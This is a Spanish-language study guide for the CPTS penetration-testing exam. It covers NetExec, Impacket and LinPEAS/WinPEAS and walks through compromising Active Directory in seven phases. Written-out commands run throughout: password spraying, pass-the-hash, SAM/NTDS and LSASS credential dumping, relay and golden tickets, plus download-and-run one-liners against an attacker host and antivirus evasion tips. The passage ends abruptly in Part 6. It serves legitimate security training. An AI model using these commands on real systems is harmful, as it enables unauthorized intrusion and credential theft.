## Filosofía general del examen CPTS

El CPTS evalúa tu capacidad de comprometer un entorno Active Directory completo de forma realista. No basta con conocer comandos sueltos: necesitas entender **el flujo**, saber cuándo usar cada herramienta y por qué. Las tres herramientas de esta guía cubren gran parte del ciclo ofensivo:

- **NetExec (nxc):** Tu navaja suiza para enumerar, autenticar, pulverizar credenciales y ejecutar comandos en red. Es lo primero que tocas y lo último que dejas.
- **Impacket:** Tu arsenal de scripts especializados para interacciones con protocolos Windows (SMB, Kerberos, MSSQL, WMI, DCOM, etc.). Donde nxc no llega, Impacket lo hace.
- **LinPEAS / WinPEAS:** Tu radar de escalada de privilegios. Los ejecutas una vez que tienes shell y necesitas encontrar el camino hacia root/SYSTEM/Administrator.

---

## PARTE 1: NETEXEC (nxc)

### 1.1 — ¿Qué es y por qué es central?

NetExec (antes CrackMapExec) es una herramienta post-explotación y enumeración masiva que habla múltiples protocolos. En el CPTS la usarás constantemente porque permite:

- Enumerar hosts, shares, usuarios, grupos y políticas de forma rápida.
- Hacer password spraying contra múltiples servicios.
- Validar credenciales (contraseña, hash NTLM, ticket Kerberos).
- Ejecutar comandos de forma remota.
- Extraer secretos (SAM, LSA, NTDS).

### 1.2 — Protocolos que maneja nxc

|Protocolo|Puerto|Cuándo usarlo|
|---|---|---|
|`smb`|445|Enumeración de hosts, shares, usuarios, ejecución remota, secretos|
|`ldap`|389/636|Enumeración de AD: usuarios, grupos, GPOs, descripciones, ACLs|
|`winrm`|5985/5986|Ejecución remota si el usuario pertenece a "Remote Management Users"|
|`mssql`|1433|Interacción con SQL Server, ejecución de comandos via xp_cmdshell|
|`rdp`|3389|Verificar acceso RDP|
|`ssh`|22|Autenticación y ejecución en hosts Linux|
|`ftp`|21|Autenticación y listado en servidores FTP|
|`wmi`|135|Ejecución remota vía WMI|

### 1.3 — Sintaxis base

```
nxc <protocolo> <target> [opciones de autenticación] [acciones]
```

El target puede ser: una IP, un rango CIDR, un archivo de IPs o un hostname.

### 1.4 — Autenticación: las tres formas

```bash
# Con contraseña
nxc smb 10.10.10.0/24 -u usuario -p 'Contraseña123'

# Con hash NTLM (Pass-the-Hash)
nxc smb 10.10.10.0/24 -u usuario -H 'aad3b435b51404eeaad3b435b51404ee:hash_ntlm'

# Con ticket Kerberos (Pass-the-Ticket)
export KRB5CCNAME=/ruta/al/ticket.ccache
nxc smb dc01.dominio.local -u usuario --use-kcache -k
```

**Tip CPTS:** Siempre intenta Pass-the-Hash antes de crackear. Si tienes un hash NTLM, muchas herramientas lo aceptan directamente. Ahorras tiempo.

### 1.5 — Enumeración (fase clave)

#### Descubrimiento de hosts vivos

```bash
nxc smb 10.10.10.0/24
```

Esto lista todos los hosts que responden por SMB, mostrando hostname, dominio, versión de OS y si SMB signing está activo. **Anotar cuáles no tienen signing** — son candidatos para relay.

#### Enumeración null session (sin credenciales)

```bash
nxc smb 10.10.10.5 --shares                  # Shares accesibles anónimamente
nxc smb 10.10.10.5 --users                   # A veces lista usuarios sin auth
nxc smb 10.10.10.5 --pass-pol                # Política de contraseñas (lockout!)
nxc smb 10.10.10.5 -u '' -p ''               # Null session explícita
nxc smb 10.10.10.5 -u 'guest' -p ''          # Cuenta guest
```

#### Enumeración autenticada (ya tienes credenciales)

```bash
# Shares y permisos
nxc smb 10.10.10.5 -u user -p pass --shares

# Spider en shares (busca archivos interesantes)
nxc smb 10.10.10.5 -u user -p pass -M spider_plus

# Usuarios del dominio
nxc smb 10.10.10.5 -u user -p pass --users

# Grupos del dominio
nxc smb 10.10.10.5 -u user -p pass --groups

# Usuarios logueados en máquinas (valioso para lateral movement)
nxc smb 10.10.10.0/24 -u user -p pass --loggedon-users

# Enumeración LDAP detallada
nxc ldap 10.10.10.5 -u user -p pass --users          # Usuarios con descripciones
nxc ldap 10.10.10.5 -u user -p pass --groups          # Grupos
nxc ldap 10.10.10.5 -u user -p pass -M get-desc-users # Descripciones (a veces tienen passwords)
```

**Tip CPTS:** Las descripciones de usuarios en AD **frecuentemente contienen contraseñas** escritas por admins perezosos. Siempre revísalas.

### 1.6 — Password Spraying

```bash
# Una contraseña contra muchos usuarios
nxc smb 10.10.10.5 -u users.txt -p 'Welcome1!' --continue-on-success

# Varias combinaciones
nxc smb 10.10.10.5 -u users.txt -p passwords.txt --continue-on-success --no-bruteforce

# Usando hash
nxc smb 10.10.10.5 -u users.txt -H hashes.txt --continue-on-success --no-bruteforce
```

**Flags críticos:**

- `--continue-on-success`: No para al primer éxito. Esencial.
- `--no-bruteforce`: Prueba user1/pass1, user2/pass2... en vez de todas las combinaciones. Útil cuando tienes pares.

**Tip CPTS:** Antes de hacer spraying, **siempre obtén la política de contraseñas** (`--pass-pol`). Necesitas saber el umbral de bloqueo y el tiempo de reset. Si el lockout es de 5 intentos con reset de 30 min, haces máximo 3-4 intentos y esperas.

### 1.7 — Interpretación de resultados

Los resultados de nxc te dicen mucho con símbolos:

```
SMB  10.10.10.5  445  DC01  [+] DOMINIO\usuario:contraseña
```

- `[+]` = Éxito — credenciales válidas.
- `[-]` = Fallo — credenciales incorrectas o cuenta bloqueada.
- `[+] ... (Pwn3d!)` = **Administrador local**. Puedes ejecutar comandos, dumpear secretos, todo.

Cuando ves **(Pwn3d!)** es señal de que puedes escalar en esa máquina.

### 1.8 — Ejecución remota de comandos

```bash
# Ejecución con diferentes métodos
nxc smb 10.10.10.5 -u admin -p pass -x 'whoami'              # cmd.exe
nxc smb 10.10.10.5 -u admin -p pass -X 'whoami'              # PowerShell
nxc winrm 10.10.10.5 -u admin -p pass -x 'whoami'            # Via WinRM
nxc winrm 10.10.10.5 -u admin -p pass -X 'Get-Process'       # PowerShell via WinRM
nxc mssql 10.10.10.5 -u sa -p pass -x 'whoami'               # Via xp_cmdshell
nxc ssh 10.10.10.5 -u user -p pass -x 'id'                   # SSH
```

### 1.9 — Dumping de secretos

```bash
# SAM (hashes locales)
nxc smb 10.10.10.5 -u admin -p pass --sam

# LSA secrets
nxc smb 10.10.10.5 -u admin -p pass --lsa

# NTDS.dit (TODOS los hashes del dominio — solo en DCs)
nxc smb 10.10.10.5 -u admin -p pass --ntds

# NTDS con historial
nxc smb 10.10.10.5 -u admin -p pass --ntds --history
```

**Tip CPTS:** Si consigues `--ntds` ya tienes el dominio comprometido. Pero antes de eso, `--sam` y `--lsa` en estaciones de trabajo pueden darte hashes que se reusan en otras máquinas.

### 1.10 — Módulos más útiles para CPTS

```bash
# Listar módulos disponibles
nxc smb -L
nxc ldap -L

# Módulos clave
nxc smb target -u user -p pass -M spider_plus              # Buscar archivos en shares
nxc smb target -u user -p pass -M spider_plus -o READ_ONLY=false  # Con descarga
nxc ldap target -u user -p pass -M get-desc-users           # Descripciones de usuarios
nxc ldap target -u user -p pass -M daclread -o TARGET=usuario_objetivo  # Leer DACLs/ACLs
nxc ldap target -u user -p pass -M adcs                     # Enumerar AD CS templates
nxc smb target -u user -p pass -M lsassy                    # Dump LSASS en memoria
nxc smb target -u user -p pass -M nanodump                  # Dump LSASS alternativo
nxc smb target -u user -p pass -M webdav                    # Detectar WebDAV
nxc smb target -u user -p pass -M petitpotam                # Coerce authentication
```

### 1.11 — Base de datos de nxc

nxc almacena automáticamente todo lo que encuentra en una base de datos SQLite. Esto es muy útil:

```bash
nxcdb                             # Abrir la DB interactiva
# Dentro:
hosts                             # Ver todos los hosts descubiertos
creds                             # Ver todas las credenciales encontradas
```

---

## PARTE 2: IMPACKET

### 2.1 — ¿Qué es Impacket?

Impacket es una colección de clases Python para trabajar con protocolos de red. Contiene docenas de scripts, pero para el CPTS necesitas dominar un subconjunto específico. Los scripts viven típicamente en `/usr/share/impacket/` o se invocan como `impacket-<nombre>`.

### 2.2 — Convenciones de autenticación (aplica a casi todos los scripts)

```bash
# Contraseña
impacket-script dominio/usuario:'contraseña'@10.10.10.5

# Hash NTLM (Pass-the-Hash)
impacket-script dominio/usuario@10.10.10.5 -hashes aad3b435b51404eeaad3b435b51404ee:hash_ntlm

# Ticket Kerberos
export KRB5CCNAME=ticket.ccache
impacket-script dominio/usuario@dc01.dominio.local -k -no-pass

# Sin credenciales (null session)
impacket-script dominio/''@10.10.10.5 -no-pass
```

**Tip CPTS:** El formato siempre es `DOMINIO/usuario:contraseña@target`. Si no hay dominio, puedes poner `.` o el nombre de la máquina. Para Kerberos, el target **debe ser el FQDN** (hostname.dominio.local), no la IP.

### 2.3 — Scripts de ejecución remota

Estos te dan shell interactiva o semi-interactiva en máquinas Windows remotas. Cada uno usa un mecanismo diferente:

#### psexec.py

```bash
impacket-psexec dominio/admin:'Password1'@10.10.10.5
impacket-psexec dominio/admin@10.10.10.5 -hashes :hash_ntlm
```

- Sube un binario de servicio a un share escribible (ADMIN$), lo registra como servicio y lo ejecuta.
- Da shell como **NT AUTHORITY\SYSTEM**.
- Es **ruidoso**: crea archivos en disco y registros en event logs.
- Necesita: Admin local + share ADMIN$ accesible + SMB signing no obligatorio (o hash válido).

#### smbexec.py

```bash
impacket-smbexec dominio/admin:'Password1'@10.10.10.5
```

- Similar a psexec pero no escribe binario a disco — usa un servicio temporal que ejecuta comandos vía cmd.exe.
- Menos ruidoso que psexec.
- Da shell como **SYSTEM**.

#### wmiexec.py

```bash
impacket-wmiexec dominio/admin:'Password1'@10.10.10.5
```

- Usa WMI (Windows Management Instrumentation) para ejecutar comandos.
- **No crea servicio ni escribe a disco** — más sigiloso.
- Da shell como **el usuario autenticado** (no SYSTEM).
- Los comandos se ejecutan en un proceso hijo de WMI.

#### dcomexec.py

```bash
impacket-dcomexec dominio/admin:'Password1'@10.10.10.5
```

- Usa objetos DCOM (MMC20, ShellWindows, ShellBrowserWindow).
- Alternativa cuando WMI o SMB están restringidos.
- Puedes especificar el objeto: `-object MMC20` o `-object ShellWindows`.

#### atexec.py

```bash
impacket-atexec dominio/admin:'Password1'@10.10.10.5 'whoami'
```

- Usa el Task Scheduler para ejecutar un comando.
- No interactivo — ejecuta un solo comando y devuelve el resultado.
- Útil como último recurso.

**Tip CPTS:** Si psexec falla, prueba wmiexec. Si wmiexec falla, prueba smbexec. Si smbexec falla, prueba dcomexec. Siempre ten alternativas. En el examen puedes encontrar que un método está bloqueado pero otro no.

### 2.4 — Scripts de Kerberos (críticos para AD)

#### GetNPUsers.py — AS-REP Roasting

```bash
# Con lista de usuarios (sin credenciales)
impacket-GetNPUsers dominio.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.5 -format hashcat

# Con credenciales (enumera automáticamente usuarios sin pre-auth)
impacket-GetNPUsers dominio.local/user:pass -dc-ip 10.10.10.5 -format hashcat

# Output a archivo
impacket-GetNPUsers dominio.local/user:pass -dc-ip 10.10.10.5 -format hashcat -outputfile asrep_hashes.txt
```

- Busca usuarios con **"Do not require Kerberos pre-authentication"** habilitado.
- Obtiene un AS-REP que se puede crackear offline.
- `-format hashcat` para hashcat (modo 18200), `-format john` para John.

#### GetUserSPNs.py — Kerberoasting

```bash
# Enumerar SPNs
impacket-GetUserSPNs dominio.local/user:pass -dc-ip 10.10.10.5

# Solicitar TGS (hashes crackeables)
impacket-GetUserSPNs dominio.local/user:pass -dc-ip 10.10.10.5 -request -outputfile kerberoast_hashes.txt
```

- Solicita tickets TGS para cuentas con SPNs registrados.
- Estos tickets se crackean offline (hashcat modo 13100).
- **Tip CPTS:** Busca cuentas de servicio con SPNs — muchas tienen contraseñas débiles. Prioriza las que son admin de dominio o tienen privilegios altos.

#### getTGT.py — Obtener TGT

```bash
impacket-getTGT dominio.local/usuario:'contraseña' -dc-ip 10.10.10.5
impacket-getTGT dominio.local/usuario -hashes :hash_ntlm -dc-ip 10.10.10.5
```

- Solicita un TGT (Ticket Granting Ticket) y lo guarda como .ccache.
- Lo necesitas para luego usar `-k` con otros scripts.

#### ticketer.py — Golden/Silver Tickets

```bash
# Golden Ticket
impacket-ticketer -nthash hash_krbtgt -domain-sid S-1-5-21-... -domain dominio.local admin_falso

# Silver Ticket
impacket-ticketer -nthash hash_servicio -domain-sid S-1-5-21-... -domain dominio.local -spn cifs/dc01.dominio.local admin_falso
```

- Golden Ticket: necesitas el hash del krbtgt. Acceso total al dominio.
- Silver Ticket: necesitas el hash de una cuenta de servicio. Acceso a ese servicio específico.

### 2.5 — secretsdump.py — El script más poderoso

```bash
# Remoto con credenciales
impacket-secretsdump dominio/admin:'Password1'@10.10.10.5

# Con hash
impacket-secretsdump dominio/admin@10.10.10.5 -hashes :hash_ntlm

# Solo NTDS (más rápido en DCs)
impacket-secretsdump dominio/admin:'Password1'@10.10.10.5 -just-dc

# Solo hashes NTLM del NTDS
impacket-secretsdump dominio/admin:'Password1'@10.10.10.5 -just-dc-ntlm

# Desde archivos locales (post-explotación)
impacket-secretsdump -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
```

Lo que extrae:

- **SAM hashes**: cuentas locales.
- **LSA secrets**: contraseñas en texto claro de servicios, tareas programadas, etc.
- **Cached domain credentials (DCC2)**: credenciales cacheadas de usuarios de dominio (crackeables con hashcat modo 2100, muy lentas).
- **NTDS.dit**: todos los hashes del dominio (en DCs).

**Tip CPTS:** `secretsdump` es probablemente el script de Impacket que más usarás. En cada máquina que comprometas con admin local, haz dump. Los hashes pueden reutilizarse en otras máquinas.

### 2.6 — ntlmrelayx.py — NTLM Relay

```bash
# Relay básico a un target
impacket-ntlmrelayx -t 10.10.10.6 -smb2support

# Relay a múltiples targets
impacket-ntlmrelayx -tf targets.txt -smb2support

# Relay con ejecución de comando
impacket-ntlmrelayx -t 10.10.10.6 -smb2support -c 'whoami'

# Relay con dump SAM
impacket-ntlmrelayx -t 10.10.10.6 -smb2support --sam

# Relay a LDAP (para crear máquina o modificar ACLs)
impacket-ntlmrelayx -t ldap://10.10.10.5 --escalate-user usuario
```

Requiere:

1. Que SMB signing esté **deshabilitado** en el target (nxc te dice esto).
2. Un mecanismo de coerción para que alguien se autentique contra ti (Responder, PetitPotam, PrinterBug, etc.).

**Flujo típico:**

```
1. Identificar targets sin SMB signing    →  nxc smb 10.10.10.0/24 --gen-relay-list targets.txt
2. Arrancar ntlmrelayx                    →  impacket-ntlmrelayx -tf targets.txt -smb2support
3. Arrancar Responder (sin SMB/HTTP)      →  responder -I eth0 -rdw  (desactivando SMB y HTTP en Responder.conf)
4. Esperar o forzar autenticación
5. Profitar
```

### 2.7 — mssqlclient.py — Interacción con SQL Server

```bash
impacket-mssqlclient dominio/usuario:'contraseña'@10.10.10.5
impacket-mssqlclient dominio/usuario:'contraseña'@10.10.10.5 -windows-auth
```

Dentro del cliente:

```sql
-- Verificar privilegios
SELECT IS_SRVROLEMEMBER('sysadmin');

-- Habilitar xp_cmdshell
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- Ejecutar comandos
EXEC xp_cmdshell 'whoami';

-- Enumerar linked servers
EXEC sp_linkedservers;

-- Ejecutar en linked server
EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER];
```

**Tip CPTS:** Los linked servers en MSSQL son un vector de lateral movement. A veces un SQL Server normal puede ejecutar comandos como sysadmin en otro SQL Server a través de links. Enumera siempre.

### 2.8 — Otros scripts útiles

#### lookupsid.py — Enumeración de SIDs (brute force RID)

```bash
impacket-lookupsid dominio/usuario:contraseña@10.10.10.5
impacket-lookupsid dominio/usuario:contraseña@10.10.10.5 20000   # Hasta RID 20000
```

Muy útil para enumerar usuarios cuando otros métodos fallan.

#### GetADUsers.py — Lista usuarios del dominio

```bash
impacket-GetADUsers dominio.local/usuario:contraseña -all -dc-ip 10.10.10.5
```

#### reg.py — Lectura remota del registro

```bash
impacket-reg dominio/admin:pass@10.10.10.5 query -keyName HKLM\\SOFTWARE\\Policies
```

#### smbclient.py — Cliente SMB interactivo

```bash
impacket-smbclient dominio/usuario:contraseña@10.10.10.5
```

Dentro: `shares`, `use <share>`, `ls`, `get <archivo>`, `put <archivo>`.

#### rpcdump.py — Enumerar endpoints RPC

```bash
impacket-rpcdump 10.10.10.5 | grep -i 'ms-rprn\|ms-efsr'
```

Útil para detectar si PetitPotam o PrinterBug están disponibles.

---

## PARTE 3: LINPEAS Y WINPEAS

### 3.1 — ¿Qué son?

PEAS (Privilege Escalation Awesome Scripts) son scripts de enumeración local que buscan automáticamente vectores de escalada de privilegios. Son el complemento perfecto una vez que tienes acceso a una máquina.

- **LinPEAS**: Script bash/Python para Linux.
- **WinPEAS**: Ejecutable .NET o script batch para Windows.

### 3.2 — LinPEAS

#### Transferencia y ejecución

```bash
# Desde tu máquina atacante, servir el archivo
python3 -m http.server 8080

# En la víctima
curl http://TU_IP:8080/linpeas.sh | bash                # Sin tocar disco
wget http://TU_IP:8080/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh

# Con output a archivo (recomendado)
./linpeas.sh -a 2>&1 | tee linpeas_output.txt
```

#### Flags importantes

```bash
./linpeas.sh              # Ejecución estándar
./linpeas.sh -a           # Todas las comprobaciones (más lento pero más completo)
./linpeas.sh -s           # Modo superrápido (menos checks)
./linpeas.sh -e /tmp      # Exportar info interesante a /tmp
./linpeas.sh -P           # Solo comprobaciones de passwords
./linpeas.sh -N           # Sin colores (para redirigir a archivo)
```

#### Código de colores — esto es CLAVE

LinPEAS usa colores para indicar severidad:

- **ROJO/AMARILLO (RED/YELLOW):** Vector de escalada casi seguro. Presta atención inmediata.
- **ROJO:** Alta probabilidad de escalada. Investiga siempre.
- **AMARILLO:** Información interesante que podría ser útil.
- **VERDE:** Información relevante pero probablemente no explotable directamente.
- **AZUL:** Información general del sistema.

#### Qué buscar en la salida de LinPEAS (por prioridad)

**1. SUID/SGID binaries inusuales**

```
Buscar: archivos con SUID que no son estándar del sistema
Recurso: GTFOBins (gtfobins.github.io)
```

Si encuentras un binario SUID no estándar, búscalo en GTFOBins. Si está ahí, probablemente puedas escalar.

**2. Capabilities**

```
Buscar: binarios con capabilities como cap_setuid, cap_net_raw, cap_dac_override
```

Capabilities peligrosas: `cap_setuid+ep`, `cap_setgid+ep`, `cap_dac_read_search+ep`, `cap_dac_override+ep`, `cap_sys_admin+ep`.

**3. Cron jobs y timers**

```
Buscar: scripts ejecutados por root que tú puedes escribir
Buscar: wildcards en comandos de cron (tar, rsync, etc.)
Buscar: paths relativos en cron (sin ruta completa al binario)
```

**4. Permisos de archivos sensibles**

```
/etc/passwd  → si es escribible, puedes añadir un usuario root
/etc/shadow  → si es legible, puedes crackear contraseñas
/etc/sudoers → si es escribible, date sudo a ti mismo
```

**5. Sudo -l (lo que puedes ejecutar como sudo)**

```
LinPEAS ejecuta sudo -l automáticamente
Buscar: entradas sin NOPASSWD que puedas explotar
Recurso: GTFOBins para cada binario permitido
```

**6. Archivos con contraseñas**

```
Buscar: archivos de configuración con contraseñas en claro
.bash_history, .mysql_history, archivos .conf, .env, .ini
Contraseñas hardcodeadas en scripts
SSH keys privadas
```

**7. Información de red interna**

```
Interfaces de red internas
Puertos escuchando en localhost (servicios internos no expuestos)
Conexiones activas
```

**8. Kernel y distribución**

```
Versión de kernel → buscar exploits conocidos (último recurso)
```

**Tip CPTS:** No saltes directamente a kernel exploits. El examen rara vez requiere eso. Primero agota misconfigurations, permisos incorrectos, credenciales en archivos, sudo mal configurado, etc.

### 3.3 — WinPEAS

#### Transferencia y ejecución

```powershell
# Desde PowerShell
IEX(New-Object Net.WebClient).downloadString('http://TU_IP:8080/winPEASany.exe')

# Descarga y ejecución
certutil -urlcache -split -f http://TU_IP:8080/winPEASany.exe C:\Temp\winpeas.exe
C:\Temp\winpeas.exe

# Con output a archivo
.\winPEASany.exe log=C:\Temp\winpeas_output.txt

# Versión .bat (si AV bloquea el exe)
.\winPEAS.bat
```

**Tip CPTS:** Si el AV bloquea winPEAS, usa la versión .bat (menos completa pero no es detectada) o haz la enumeración manual.

#### Ejecución selectiva

```cmd
winPEASany.exe quiet                    # Solo muestra lo importante
winPEASany.exe systeminfo               # Info del sistema
winPEASany.exe userinfo                 # Info de usuarios
winPEASany.exe servicesinfo             # Servicios
winPEASany.exe applicationsinfo         # Aplicaciones instaladas
winPEASany.exe networkinfo              # Red
winPEASany.exe windowscreds             # Credenciales de Windows
```

#### Qué buscar en la salida de WinPEAS (por prioridad)

**1. Privilegios del token actual**

```
SeImpersonatePrivilege  → Potato attacks (JuicyPotato, PrintSpoofer, GodPotato, etc.)
SeAssignPrimaryTokenPrivilege → Similar
SeBackupPrivilege → Leer cualquier archivo (SAM, NTDS)
SeRestorePrivilege → Escribir cualquier archivo
SeDebugPrivilege → Inyección en procesos privilegiados
SeTakeOwnershipPrivilege → Tomar ownership de cualquier objeto
SeLoadDriverPrivilege → Cargar drivers (kernel exploit)
```

**Tip CPTS:** Si ves `SeImpersonatePrivilege` en una cuenta de servicio (IIS, MSSQL), piensa inmediatamente en PrintSpoofer o GodPotato. Es un escalamiento casi garantizado a SYSTEM.

**2. Servicios mal configurados**

```
Unquoted service paths → Si el path tiene espacios sin comillas y puedes escribir en directorios intermedios
Servicios con permisos débiles → Puedes modificar el binPath
Servicios corriendo como SYSTEM con ejecutables escribibles
```

**3. Tareas programadas**

```
Tareas corriendo como otro usuario con scripts/ejecutables que puedes modificar
```

**4. AlwaysInstallElevated**

```
Si HKLM\...\AlwaysInstallElevated = 1 Y
   HKCU\...\AlwaysInstallElevated = 1
→ Puedes instalar un MSI malicioso como SYSTEM
```

**5. Credenciales almacenadas**

```
Cached credentials (cmdkey /list)
WiFi passwords
Credenciales en registro
AutoLogon credentials
SAM/SYSTEM accesibles (copias de backup)
Archivos de configuración web (web.config, connectionStrings)
Archivos unattend.xml, sysprep.xml
KeePass databases
```

**6. Historial de PowerShell**

```
C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

A menudo contiene contraseñas en comandos anteriores.

**7. Información de red**

```
Interfaces internas
Puertos escuchando localmente
Rutas de red
Conexiones establecidas
```

---

## PARTE 4: FLUJO COMPLETO PARA CPTS

### 4.1 — Fases del ataque con las tres herramientas

```
┌─────────────────────────────────────────────────────────────────────────┐
│ FASE 1: RECONOCIMIENTO Y ENUMERACIÓN DE RED                           │
│                                                                        │
│  nxc smb 10.10.10.0/24                     → Hosts vivos, OS, dominio │
│  nxc smb 10.10.10.0/24 --shares            → Shares anónimos         │
│  nxc smb 10.10.10.0/24 --pass-pol          → Política de passwords   │
│  nxc smb 10.10.10.0/24 --gen-relay-list    → Targets sin signing     │
│  impacket-lookupsid dom/''@DC -no-pass     → Enumerar usuarios       │
├─────────────────────────────────────────────────────────────────────────┤
│ FASE 2: OBTENER PRIMERAS CREDENCIALES                                 │
│                                                                        │
│  Opciones:                                                             │
│  • Null sessions / Guest → archivos con passwords en shares           │
│  • AS-REP Roasting → impacket-GetNPUsers                              │
│  • LLMNR/NBT-NS Poisoning → Responder → capturar hashes NTLMv2      │
│  • NTLM Relay → impacket-ntlmrelayx                                  │
│  • Password spraying → nxc smb -u users.txt -p 'common_pass'         │
│  • Servicios vulnerables (web, FTP anónimo, etc.)                     │
├─────────────────────────────────────────────────────────────────────────┤
│ FASE 3: ENUMERACIÓN AUTENTICADA                                       │
│                                                                        │
│  nxc smb/ldap target -u user -p pass --users/--groups/--shares        │
│  nxc ldap target -u user -p pass -M get-desc-users                    │
│  nxc smb target -u user -p pass -M spider_plus                        │
│  impacket-GetUserSPNs → Kerberoasting                                │
│  BloodHound collection                                                 │
├─────────────────────────────────────────────────────────────────────────┤
│ FASE 4: ACCESO INICIAL A MÁQUINA                                      │
│                                                                        │
│  nxc winrm target -u user -p pass → verificar acceso WinRM           │
│  impacket-psexec/wmiexec/smbexec → shell remota (si admin local)     │
│  evil-winrm → shell via WinRM                                         │
│  ssh → si es Linux                                                     │
├─────────────────────────────────────────────────────────────────────────┤
│ FASE 5: ESCALADA DE PRIVILEGIOS LOCAL                                 │
│                                                                        │
│  Linux → LinPEAS → analizar colores rojo/amarillo                     │
│  Windows → WinPEAS → SeImpersonate, servicios, creds                 │
│  Escalar a root/SYSTEM/Administrator                                   │
├─────────────────────────────────────────────────────────────────────────┤
│ FASE 6: POST-EXPLOTACIÓN Y LATERAL MOVEMENT                          │
│                                                                        │
│  impacket-secretsdump → dump hashes locales                           │
│  nxc smb 10.10.10.0/24 -u user -H hash → probar hashes en red       │
│  nxc smb targets -u admin -H hash --sam/--lsa                         │
│  Reusar credenciales encontradas                                       │
│  Repetir desde Fase 3 con nuevas credenciales                         │
├─────────────────────────────────────────────────────────────────────────┤
│ FASE 7: COMPROMISO DEL DOMINIO                                        │
│                                                                        │
│  DCSync → impacket-secretsdump -just-dc                               │
│  O bien: acceso como admin en DC                                       │
│  nxc smb DC -u domainadmin -H hash --ntds                             │
│  Golden/Silver Ticket → impacket-ticketer (persistencia)              │
└─────────────────────────────────────────────────────────────────────────┘
```

### 4.2 — El ciclo de credenciales (mental model)

En el CPTS, el progreso se mide en credenciales. Cada credencial nueva abre nuevas puertas:

```
Credencial encontrada
    ↓
¿En qué máquinas funciona?     →  nxc smb 10.10.10.0/24 -u user -p pass
    ↓
¿Tiene admin local en alguna?  →  Buscar "(Pwn3d!)"
    ↓
SÍ → secretsdump → nuevos hashes → repetir ciclo
NO → ¿Puede hacer Kerberoast/AS-REP? → nuevos hashes → crackear → repetir
NO → ¿Tiene acceso a shares interesantes? → buscar más credenciales
NO → ¿Puede acceder por WinRM/SSH? → acceder → PEAS → escalar → repetir
```

---

## PARTE 5: TIPS ESPECÍFICOS PARA EL EXAMEN

### 5.1 — Tips generales

1. **Documenta todo.** Usa CherryTree, Obsidian o cualquier herramienta de notas. Anota cada credencial, cada hash, cada host y su relación. En un entorno complejo, perderás el hilo si no documentas.
    
2. **Organiza las credenciales.** Mantén un archivo de credenciales actualizado:
    
    ```
    usuario:contraseña:hash:donde_funciona:nivel_de_acceso
    ```
    
3. **Siempre prueba credenciales nuevas contra toda la red.** Cada vez que obtengas un usuario/contraseña/hash nuevo, haz spraying con nxc contra todos los hosts.
    
4. **No ignores Linux.** El CPTS tiene hosts Linux además de Windows. LinPEAS en Linux es igual de importante que WinPEAS en Windows.
    
5. **Lee la salida completa.** Tanto de PEAS como de nxc. Un dato que parece trivial puede ser la pieza que te falta.
    
6. **Time management.** El examen tiene tiempo limitado. Si llevas más de 1-2 horas atascado en algo, cambia de enfoque. Vuelve más tarde con ojos frescos.
    

### 5.2 — Errores comunes

1. **No revisar la política de contraseñas antes de hacer spraying.** Bloquear cuentas puede arruinar tu examen.
    
2. **Olvidar probar null sessions y guest.** A veces lo más simple funciona.
    
3. **No mirar las descripciones de usuarios.** `nxc ldap -M get-desc-users` puede darte contraseñas gratis.
    
4. **Ignorar shares legibles.** Spider_plus puede encontrar archivos de configuración, scripts con credenciales, backups, etc.
    
5. **No intentar Pass-the-Hash.** Si tienes un hash NTLM, pruébalo antes de intentar crackearlo.
    
6. **Usar IP en vez de FQDN con Kerberos.** Kerberos necesita nombres de host, no IPs.
    
7. **Olvidar revisar el historial de PowerShell.** Es un vector real que aparece frecuentemente.
    
8. **No comprobar SeImpersonatePrivilege.** En cuentas de servicio, casi siempre puedes escalar con Potato.
    

### 5.3 — Cheatsheet rápida de cracking

```bash
# NTLMv2 (capturado con Responder)
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt

# NTLM (de SAM/secretsdump)
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt

# Kerberoasting (TGS)
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt

# AS-REP Roasting
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt

# DCC2 (cached domain creds) — MUY LENTO
hashcat -m 2100 hash.txt /usr/share/wordlists/rockyou.txt

# Con reglas para mayor efectividad
hashcat -m <modo> hash.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule
```

### 5.4 — Troubleshooting rápido

|Problema|Solución|
|---|---|
|psexec falla|Probar wmiexec, smbexec, dcomexec, atexec|
|"STATUS_LOGON_FAILURE"|Credenciales incorrectas o cuenta bloqueada|
|"STATUS_ACCOUNT_LOCKED_OUT"|Has bloqueado la cuenta. Espera el reset period|
|Kerberos "KRB_AP_ERR_SKEW"|Sincroniza tu reloj: `ntpdate <dc_ip>`|
|nxc muestra [+] pero no (Pwn3d!)|Credenciales válidas pero no eres admin local|
|winPEAS bloqueado por AV|Usa winPEAS.bat o enumeración manual|
|Relay no funciona|Verifica que SMB signing está deshabilitado en target|
|secretsdump "Access Denied"|No eres admin local o falta el share ADMIN$|
|LDAP queries fallan|Prueba con `-dc-ip` explícito y FQDN del dominio|

### 5.5 — Comandos que debes tener en la punta de los dedos

```bash
# === ENUMERACIÓN INICIAL ===
nxc smb 10.10.10.0/24
nxc smb target --shares
nxc smb target --pass-pol
nxc smb target -u '' -p '' --users

# === CON CREDENCIALES ===
nxc smb 10.10.10.0/24 -u user -p pass --shares
nxc ldap target -u user -p pass -M get-desc-users
nxc smb target -u user -p pass -M spider_plus
impacket-GetUserSPNs dom/user:pass -dc-ip DC -request
impacket-GetNPUsers dom/ -usersfile users.txt -no-pass -dc-ip DC

# === ACCESO ===
impacket-psexec dom/admin:pass@target
impacket-wmiexec dom/admin:pass@target
evil-winrm -i target -u admin -p pass

# === POST-EXPLOTACIÓN ===
impacket-secretsdump dom/admin:pass@target
nxc smb 10.10.10.0/24 -u admin -H hash
./linpeas.sh -a | tee output.txt
.\winPEASany.exe quiet

# === DOMINIO ===
impacket-secretsdump dom/admin:pass@DC -just-dc
nxc smb DC -u domadmin -H hash --ntds
```

---

## PARTE 6: REFERENCIA RÁPIDA DE ARCHIVOS Y RUTAS CLAVE

### Linux — archivos que siempre revisar

```
/etc/passwd                           # Usuarios del sistema
